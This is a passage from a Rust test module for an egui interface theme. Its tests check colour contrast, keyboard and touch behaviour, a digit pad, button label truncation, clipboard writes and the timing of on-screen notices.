        let colours = [ACCENT, SUCCESS, WARNING, DANGER];
        for (i, a) in colours.iter().enumerate() {
            for b in &colours[i + 1..] {
                let d = least_difference(*a, *b);
                assert!(d >= 25.0, "{a:?} and {b:?} look alike: {d:.0}");
            }
        }
        // Allow and Deny: far apart, and one clearly lighter than the other.
        assert!(least_difference(SUCCESS, DANGER) >= 60.0);
        assert!(contrast(SUCCESS, DANGER) >= 2.0);
        // The check is worth something: the old green and red fail it.
        let old = least_difference(
            Color32::from_rgb(52, 168, 110),
            Color32::from_rgb(214, 74, 82),
        );
        assert!(old < 20.0, "{old:.0}");
    }

    #[test]
    fn button_text_and_edges_can_be_read() {
        for fill in [ACCENT, SUCCESS, WARNING, DANGER] {
            assert!(contrast(text_on(fill), fill) >= 4.5, "text on {fill:?}");
        }
        assert!(contrast(OUTLINE, SURFACE) >= 3.0);
        assert!(contrast(OUTLINE, BACKGROUND) >= 3.0);
        let styles = themed().style().text_styles.clone();
        assert!(styles[&egui::TextStyle::Small].size >= 12.0);
        assert!(styles[&egui::TextStyle::Body].size >= 14.0);
        assert!(styles[&egui::TextStyle::Button].size >= 14.0);
    }

    #[test]
    fn a_marked_button_draws_its_mark_and_keeps_its_size() {
        let size = Vec2::new(140.0, 42.0);
        let shapes = |mark: Option<Mark>| {
            let ctx = themed();
            let mut got = Vec2::ZERO;
            let out = frame(&ctx, vec![], |ui| {
                got = match mark {
                    Some(mark) => marked_button(ui, mark, "Allow", SUCCESS, size, true),
                    None => primary_button(ui, "Allow", SUCCESS, size, true),
                }
                .rect
                .size();
            });
            assert_eq!(got, size);
            out.shapes.len()
        };
        let plain = shapes(None);
        for mark in [Mark::Check, Mark::Cross, Mark::Play, Mark::Stop] {
            assert!(shapes(Some(mark)) > plain, "{mark:?} is not drawn");
        }
    }

    #[test]
    fn an_answer_button_cannot_be_reached_with_the_keyboard() {
        let press = |key| egui::Event::Key {
            key,
            physical_key: None,
            pressed: true,
            repeat: false,
            modifiers: Default::default(),
        };
        let clicks = |mark: Mark| {
            let ctx = themed();
            let size = Vec2::new(140.0, 42.0);
            let mut clicked = false;
            for key in [egui::Key::Tab, egui::Key::Tab, egui::Key::Space] {
                frame(&ctx, vec![press(key)], |ui| {
                    clicked |= marked_button(ui, mark, "Go", SUCCESS, size, true).clicked();
                });
            }
            clicked
        };
        assert!(!clicks(Mark::Check));
        // The same keys do press a button that says no, or any other.
        assert!(clicks(Mark::Cross) && clicks(Mark::Play));
    }

    #[test]
    fn badge_text_can_be_read_on_its_own_tint() {
        for colour in [ACCENT, SUCCESS, WARNING, DANGER, MUTED, TEXT, OUTLINE] {
            let tint = blend(colour.gamma_multiply(0.18), SURFACE);
            let text = readable(colour, tint);
            assert!(contrast(text, tint) >= 4.5, "{colour:?}");
        }
        // The colour itself where it is readable already.
        let tint = blend(SUCCESS.gamma_multiply(0.18), SURFACE);
        assert_eq!(readable(SUCCESS, tint), SUCCESS);
        // MUTED ("via VPN") was 4.3 before.
        let tint = blend(MUTED.gamma_multiply(0.18), SURFACE);
        assert!(contrast(MUTED, tint) < 4.5);
    }

    #[test]
    fn the_theme_is_always_dark_and_uses_the_palette() {
        let ctx = themed();
        let style = ctx.style();
        assert!(style.visuals.dark_mode);
        assert_eq!(style.visuals.panel_fill, BACKGROUND);
        assert_eq!(style.visuals.window_fill, SURFACE);
        assert_eq!(style.visuals.override_text_color, Some(TEXT));
        assert_eq!(style.visuals.window_stroke.color, BORDER);
        assert_eq!(style.spacing.item_spacing, Vec2::new(8.0, 8.0));
    }

    #[test]
    fn applying_the_theme_twice_changes_nothing() {
        let ctx = themed();
        let once = format!("{:?}", ctx.style().visuals);
        apply_theme(&ctx);
        assert_eq!(format!("{:?}", ctx.style().visuals), once);
    }

    #[test]
    fn touch_sizes_make_targets_at_least_finger_sized() {
        let ctx = themed();
        apply_touch_sizes(&ctx);
        let spacing = ctx.style().spacing.clone();
        assert!(spacing.interact_size.x >= TOUCH_TARGET);
        assert!(spacing.interact_size.y >= TOUCH_TARGET);
        // The dark theme is kept.
        assert_eq!(ctx.style().visuals.panel_fill, BACKGROUND);
    }

    fn touch_event() -> egui::Event {
        egui::Event::Touch {
            device_id: egui::TouchDeviceId(0),
            id: egui::TouchId(1),
            phase: egui::TouchPhase::Start,
            pos: egui::pos2(10.0, 10.0),
            force: None,
        }
    }

    #[test]
    fn a_mouse_only_window_keeps_compact_sizes_until_the_first_touch() {
        let ctx = themed();
        let compact = ctx.style().spacing.interact_size.y;
        assert!(compact < TOUCH_TARGET);
        frame(&ctx, vec![], |_| {});
        assert!(!adapt_to_touch(&ctx));
        assert!(!touch_mode(&ctx));
        // A frame with a touch event: the check runs inside the frame, as the
        // windows do, and the next frame sees the new style.
        let mut on = false;
        let _ = ctx.run(input(vec![touch_event()]), |ctx| on = adapt_to_touch(ctx));
        assert!(on);
        assert!(touch_mode(&ctx));
        assert!(ctx.style().spacing.interact_size.y >= TOUCH_TARGET);
        assert!(ctx.style().spacing.slider_rail_height >= 16.0);
        // Stays on when later frames have no touch.
        let _ = ctx.run(input(vec![]), |ctx| on = adapt_to_touch(ctx));
        assert!(on);
    }

    #[test]
    fn pad_keys_type_digits_up_to_the_limit_and_backspace() {
        let mut t = String::new();
        for k in "123456".chars() {
            pad_key_press(&mut t, k, 6);
        }
        assert_eq!(t, "123456");
        pad_key_press(&mut t, '7', 6);
        assert_eq!(t, "123456", "no seventh digit");
        pad_key_press(&mut t, 'x', 6);
        assert_eq!(t, "123456", "not a digit");
        pad_key_press(&mut t, '<', 6);
        assert_eq!(t, "12345");
        let mut empty = String::new();
        pad_key_press(&mut empty, '<', 6);
        assert!(empty.is_empty());
    }

    #[test]
    fn tapping_the_pad_types_into_the_text() {
        let ctx = themed();
        apply_touch_sizes(&ctx);
        let mut text = String::new();
        let mut keys = Vec::new();
        // A grid is sized on its first frame and placed on its second.
        for _ in 0..2 {
            frame(&ctx, vec![], |ui| {
                keys = digit_pad(ui, &mut String::new(), 6);
            });
        }
        let pos = keys.iter().find(|(k, _)| *k == '5').unwrap().1.center();
        for pressed in [true, false] {
            let events = vec![
                egui::Event::PointerMoved(pos),
                egui::Event::PointerButton {
                    pos,
                    button: egui::PointerButton::Primary,
                    pressed,
                    modifiers: Default::default(),
                },
            ];
            frame(&ctx, events, |ui| {
                digit_pad(ui, &mut text, 6);
            });
        }
        assert_eq!(text, "5");
    }

    #[test]
    fn tab_passes_a_greyed_out_button() {
        let ctx = themed();
        let mut last_has_focus = false;
        for _ in 0..2 {
            let tab = egui::Event::Key {
                key: egui::Key::Tab,
                physical_key: None,
                pressed: true,
                repeat: false,
                modifiers: Default::default(),
            };
            frame(&ctx, vec![tab], |ui| {
                let _ = ui.button("First");
                primary_button(ui, "Start", ACCENT, Vec2::new(200.0, 48.0), false);
                last_has_focus = ui.button("Last").has_focus();
            });
        }
        assert!(last_has_focus);
    }

    #[test]
    fn every_key_of_the_pad_has_its_signs_in_the_font_and_the_same_size() {
        let ctx = themed();
        apply_touch_sizes(&ctx);
        let mut text = String::new();
        let mut keys = Vec::new();
        for _ in 0..2 {
            let output = ctx.run(egui::RawInput::default(), |ctx| {
                egui::CentralPanel::default().show(ctx, |ui| {
                    keys = digit_pad(ui, &mut String::new(), 6);
                });
            });
            text.clear();
            for clipped in &output.shapes {
                collect_text(&clipped.shape, &mut text);
            }
        }
        assert!(text.contains("Delete"), "{text:?}");
        for (key, rect) in &keys {
            assert_eq!(rect.size(), keys[0].1.size(), "key {key:?}");
        }
        let font = egui::TextStyle::Button.resolve(&ctx.style());
        let missing: Vec<char> = text
            .chars()
            .filter(|c| !c.is_whitespace() && !ctx.fonts(|f| f.has_glyph(&font, *c)))
            .collect();
        assert!(missing.is_empty(), "drawn as empty boxes: {missing:?}");
    }

    #[test]
    fn touch_size_raises_height_only_in_touch_mode() {
        let ctx = themed();
        let mut small = Vec2::ZERO;
        frame(&ctx, vec![], |ui| {
            small = touch_size(ui, Vec2::new(100.0, 32.0));
        });
        assert_eq!(small, Vec2::new(100.0, 32.0));
        apply_touch_sizes(&ctx);
        let mut big = Vec2::ZERO;
        let mut tall = Vec2::ZERO;
        frame(&ctx, vec![], |ui| {
            big = touch_size(ui, Vec2::new(100.0, 32.0));
            tall = touch_size(ui, Vec2::new(100.0, 80.0));
        });
        assert_eq!(big, Vec2::new(100.0, TOUCH_TARGET));
        assert_eq!(tall, Vec2::new(100.0, 80.0));
    }

    #[test]
    fn a_long_name_is_cut_to_the_button_and_a_short_one_is_not() {
        let ctx = themed();
        let (mut short, mut long, mut none) = Default::default();
        frame(&ctx, vec![], |ui| {
            short = button_text(ui, "Share to ", "TV", 300.0);
            long = button_text(ui, "Share to ", &"Wide Name ".repeat(9), 300.0);
            none = button_text(ui, "Share to ", "TV", 60.0);
        });
        assert_eq!(short, "Share to TV");
        assert!(long.starts_with("Share to Wide") && long.ends_with('…'));
        assert!(long.chars().count() < 40, "{long}");
        assert_eq!(none, "Share to");
    }

    #[test]
    fn a_primary_button_has_the_size_asked_for() {
        let ctx = themed();
        let mut size = Vec2::ZERO;
        frame(&ctx, vec![], |ui| {
            size = primary_button(ui, "Start", ACCENT, Vec2::new(220.0, 52.0), true)
                .rect
                .size();
        });
        assert_eq!(size, Vec2::new(220.0, 52.0));
    }

    #[test]
    fn a_disabled_primary_button_is_disabled_and_cannot_be_clicked() {
        let ctx = themed();
        let mut enabled = true;
        frame(&ctx, vec![], |ui| {
            enabled = primary_button(ui, "Start", ACCENT, Vec2::new(200.0, 48.0), false).enabled();
        });
        assert!(!enabled);
        assert!(!press_primary_button(false));
    }

    #[test]
    fn an_enabled_primary_button_can_be_clicked() {
        assert!(press_primary_button(true));
    }

    #[test]
    fn a_card_uses_the_full_width_and_returns_its_contents() {
        let ctx = themed();
        let mut avail = 0.0;
        let mut inner_width = 0.0;
        let mut value = 0;
        frame(&ctx, vec![], |ui| {
            avail = ui.available_width();
            value = card(ui, |ui| {
                ui.label("hello");
                inner_width = ui.min_rect().width();
                7
            });
        });
        assert_eq!(value, 7);
        // The inner width is the outer width less the 14 px margin on each side.
        assert!(
            (inner_width - (avail - 28.0)).abs() < 1.0,
            "{inner_width} {avail}"
        );
    }

    #[test]
    fn badge_and_stat_draw_their_text() {
        let ctx = themed();
        let out = frame(&ctx, vec![], |ui| {
            badge(ui, "Receiving", SUCCESS);
            stat(ui, "1080p", "Resolution");
        });
        let mut text = String::new();
        for clipped in &out.shapes {
            collect_text(&clipped.shape, &mut text);
        }
        for expected in ["Receiving", "1080p", "Resolution"] {
            assert!(
                text.contains(expected),
                "{expected:?} not drawn in {text:?}"
            );
        }
    }

    #[test]
    fn the_clipboard_is_written_once_per_frame() {
        let ctx = egui::Context::default();
        let mut seen = Vec::new();
        for _ in 0..2 {
            let output = ctx.run(egui::RawInput::default(), |ctx| {
                seen.push(clipboard_free(ctx));
                copy_text(ctx, "first".into());
                seen.push(clipboard_free(ctx));
            });
            assert_eq!(output.platform_output.copied_text, "first");
        }
        assert_eq!(seen, [true, false, true, false]);
    }

    /// A window without focus may write only where the system takes the
    /// write (#239): on macOS it may, elsewhere the text waits.
    #[test]
    fn a_window_without_focus_writes_only_where_the_system_takes_it() {
        let ctx = egui::Context::default();
        let mut free = None;
        let input = egui::RawInput {
            focused: false,
            ..Default::default()
        };
        let _ = ctx.run(input, |ctx| free = Some(clipboard_free(ctx)));
        assert_eq!(free, Some(!CLIPBOARD_WRITE_NEEDS_FOCUS));
        assert_eq!(CLIPBOARD_WRITE_NEEDS_FOCUS, !cfg!(target_os = "macos"));
    }

    #[test]
    fn a_long_name_is_cut_but_keeps_its_number() {
        let ctx = egui::Context::default();
        let mut texts = Vec::new();
        let _ = ctx.run(Default::default(), |ctx| {
            egui::CentralPanel::default().show(ctx, |ui| {
                texts = ["", " (2)", " (12)"]
                    .map(|n| {
                        button_text(
                            ui,
                            "Share to ",
                            &format!("{}{n}", "wide ".repeat(30)),
                            300.0,
                        )
                    })
                    .to_vec();
            });
        });
        assert!(texts[0].ends_with('…'), "{texts:?}");
        assert!(
            texts[1].ends_with("… (2)") && texts[2].ends_with("… (12)"),
            "{texts:?}"
        );
        assert!(texts.iter().all(|t| t.chars().count() < 60), "{texts:?}");
    }

    #[test]
    fn a_notice_waits_until_it_was_seen_in_a_focused_window() {
        let ctx = egui::Context::default();
        let start = Instant::now();
        let mut notice = Notice::new("Text arrived".to_string());
        let mut draw = |focused: bool, now: Instant| {
            let input = egui::RawInput {
                focused,
                ..Default::default()
            };
            let _ = ctx.run(input, |ctx| {
                egui::CentralPanel::default().show(ctx, |ui| notice.show(ui, now));
            });
            (
                notice.is_over(now + NOTICE_TIME / 2),
                notice.is_over(now + NOTICE_TIME),
            )
        };
        // Nobody can see it: its time does not run.
        assert_eq!(draw(false, start), (false, false));
        // Seen an hour later: from then on.
        let later = start + Duration::from_secs(3600);
        assert_eq!(draw(true, later), (false, true));
    }
}
